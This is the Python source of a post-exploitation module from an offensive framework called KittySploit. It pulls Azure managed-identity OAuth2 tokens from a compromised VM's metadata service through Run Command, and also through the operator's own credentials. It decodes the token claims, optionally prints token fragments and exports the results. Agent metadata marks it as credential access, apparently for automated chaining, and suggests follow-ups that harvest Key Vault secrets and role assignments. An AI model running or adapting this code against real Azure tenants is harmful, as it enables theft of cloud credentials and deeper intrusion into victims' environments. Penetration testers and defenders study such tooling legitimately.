#!/usr/bin/env python3
# -*- coding: utf-8 -*-

import json

from kittysploit import *
from lib.post.azure import AzurePostMixin


class Module(Post, AzurePostMixin):
    __info__ = {
        "name": "Azure Managed Identity Token",
        "description": (
            "Request OAuth2 tokens via the Azure Instance Metadata Service (IMDS) from "
            "the guest VM, or via DefaultAzureCredential from the operator context."
        ),
        "author": "KittySploit Team",
        "session_type": SessionType.AZURE_RUN_COMMAND,
        "tags": ["azure", "cloud", "imds", "managed-identity", "token"],
        "agent": {
            "risk": "intrusive",
            "effects": ["credential_access", "api_request"],
            "expected_requests": 3,
            "reversible": True,
            "approval_required": True,
            "produces": ["credentials", "cloud_identity"],
            "chain": {
                "consumes_capabilities": ["cloud_identity"],
                "produces_capabilities": ["cloud_credentials"],
                "suggested_followups": [
                    "post/azure/gather/role_assignments",
                    "post/azure/gather/key_vault_secrets",
                ],
            },
        },
    }

    resource = OptString(
        "https://management.azure.com/",
        "Token audience/resource URL",
        False,
    )
    use_imds = OptBool(True, "Query IMDS from target VM via Run Command", False)
    use_operator_cred = OptBool(True, "Also fetch token via DefaultAzureCredential (operator)", False)
    show_token = OptBool(False, "Print token prefix (noisy)", False)
    export_json = OptString("", "Optional JSON export (tokens redacted unless show_token)", False)

    def run(self):
        try:
            results = {}
            print_info("=" * 80)

            if self.use_imds:
                print_status("IMDS token (guest VM)")
                imds = self._azure_imds_token_from_vm(str(self.resource or ""))
                results["imds"] = imds
                if imds.get("ok"):
                    print_success(f"  client_id={imds.get('client_id')} expires_in={imds.get('expires_in')}")
                    if self.show_token:
                        tok = str(imds.get("access_token") or "")
                        print_info(f"  token: {tok[:20]}…{tok[-12:]}" if len(tok) > 40 else "  token: (short)")
                else:
                    print_warning(f"  {imds.get('error') or 'failed'}")

            if self.use_operator_cred:
                print_status("Operator DefaultAzureCredential token")
                try:
                    cred = self._azure_credential()
                    audience = str(self.resource or "https://management.azure.com/").rstrip("/") + "/.default"
                    if not audience.startswith("https://"):
                        audience = "https://management.azure.com/.default"
                    token = cred.get_token(audience if ".default" in audience else audience + "/.default")
                    raw = getattr(token, "token", "") or ""
                    results["operator"] = {"ok": bool(raw), "length": len(raw)}
                    if raw:
                        claims = self.entra_decode_jwt_claims(raw)
                        print_info(f"  oid={claims.get('oid')} appid={claims.get('appid')}")
                        if self.show_token:
                            print_info(f"  token: {raw[:20]}…{raw[-12:]}" if len(raw) > 40 else "  token: (short)")
                except Exception as exc:
                    results["operator"] = {"ok": False, "error": str(exc)}
                    print_warning(str(exc))

            payload = dict(results)
            if not self.show_token:
                for block in payload.values():
                    if isinstance(block, dict) and "access_token" in block:
                        block.pop("access_token", None)

            if self.export_json:
                relpath = str(self.export_json).lstrip("/")
                if self.write_out_dir(relpath, json.dumps(payload, indent=2), quiet=True):
                    print_success(f"Exported to {self.output_dir_path(relpath)}")

            return self.module_result(success=True, data=payload)
        except Exception as exc:
            print_error(str(exc))
            return False